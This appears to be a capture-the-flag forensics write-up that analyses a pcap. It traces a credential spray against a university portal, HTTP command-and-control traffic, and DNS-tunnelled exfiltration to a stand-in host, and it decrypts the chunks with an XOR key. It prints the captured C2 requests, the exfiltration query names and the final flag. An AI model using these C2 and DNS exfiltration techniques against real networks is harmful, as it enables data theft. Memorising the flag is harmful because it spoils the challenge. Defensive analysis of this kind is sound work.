# Operation Pale Horizon

## Challenge information

**Description**

Investigate the provided security logs to identify the compromised workstation, trace the attacker’s activity, and uncover the data exfiltration technique used to recover the hidden flag. Flag Format: isfcr{...}

**Provided file(s)**

- `2e07586e-622a-42a2-8b52-ced27725f8e2.pcap`

## Flag

```text
isfcr{6dfe982178c6}
```

## Executive summary

An external source performs a credential spray against `portal.example.edu`. Authentication succeeds for `svc-report` with `Autumn2026!`. Later, workstation `10.31.22.131` establishes an HTTP C2 session with `198.235.23.32` using SID `8cdf9b16`, then exfiltrates encrypted data inside DNS query labels. Ordering, hex-decoding, and XOR-decrypting the DNS chunks recovers the hostname `workstation-08` and the flag.

## Incident facts

| Item | Value |
|---|---|
| Spray source | `203.176.99.156` |
| Portal | `10.31.22.20` / `portal.example.edu` |
| Compromised account | `svc-report` |
| Password | `Autumn2026!` |
| Workstation IP | `10.31.22.131` |
| Workstation hostname | `workstation-08` |
| C2 | `198.235.23.32` / `cdn92-edge.example.org` |
| SID / XOR key | `8cdf9b16` |
| Exfiltration | DNS query-name tunneling |

## 1. Identify credential spraying

Apply:

```text
http.request.method == "POST" && ip.src == 203.176.99.156
```

The source tests many users against a small common-password set. Most responses are `401 Unauthorized`. Frame 187 contains:

```text
username=svc-report&password=Autumn2026!
```

Frame 188 returns `HTTP/1.1 200 OK` and `welcome`.

## 2. Trace C2 activity

Apply:

```text
ip.addr == 198.235.23.32
```

The workstation opens:

```text
POST /api/v1/session/open?sid=8cdf9b16&keylen=4
Host: cdn92-edge.example.org
```

It then polls `/api/v1/agent/poll` with counters `n=0` through `n=5`. This recurring traffic identifies `10.31.22.131` as compromised.

## 3. Recover DNS chunks

Apply:

```text
dns.qry.name contains "cdn92-edge.example.org"
```

The sequence is:

```text
init-8cdf9b16.cdn92-edge.example.org
d01-c490c842b1a8f464e7acef77.cdn92-edge.example.org
d02-f8b6f478a1efa32dd98cde44.cdn92-edge.example.org
d03-b1aced75a1adfe66e3adef2d.cdn92-edge.example.org
d03-b1aced75a1adfe66e3adef2d.cdn92-edge.example.org
d04-df96df2bb4bcff70b5bdaa20.cdn92-edge.example.org
d05-b799d757cbe2f265eabce96d.cdn92-edge.example.org
d05-b799d757cbe2f265eabce96d.cdn92-edge.example.org
d06-babbfd73b5e7a927bbe7f820.cdn92-edge.example.org
d07-f1.cdn92-edge.example.org
fin-7.cdn92-edge.example.org
```

Deduplicate repeated `d03` and `d05`, then concatenate `d01`-`d07`.

## 4. Decrypt

The URL says `keylen=4`; SID `8cdf9b16` is four bytes when interpreted as hex:

```text
8c df 9b 16
```

In CyberChef:

1. Paste concatenated chunk data.
2. **From Hex**.
3. **XOR** using hex key `8cdf9b16` in repeating mode.

Recovered text:

```text
HOST=workstation-08;USER=svc-report;SID=8cdf9b16;FLAG=isfcr{6dfe982178c6}
```

## TShark commands

```bash
# Login attempts
tshark -r 2e07586e-622a-42a2-8b52-ced27725f8e2.pcap \
  -Y 'http.request.method == "POST" && ip.src == 203.176.99.156'

# Exfiltration queries
tshark -r 2e07586e-622a-42a2-8b52-ced27725f8e2.pcap \
  -Y 'dns.qry.name contains "cdn92-edge.example.org"' \
  -T fields -e frame.number -e dns.qry.name
```

## Security interpretation

The sequence is password spraying → service-account compromise → HTTP C2 → DNS tunneling. The DNS channel succeeds because resolvers commonly permit outbound queries and the ciphertext resembles opaque CDN labels.
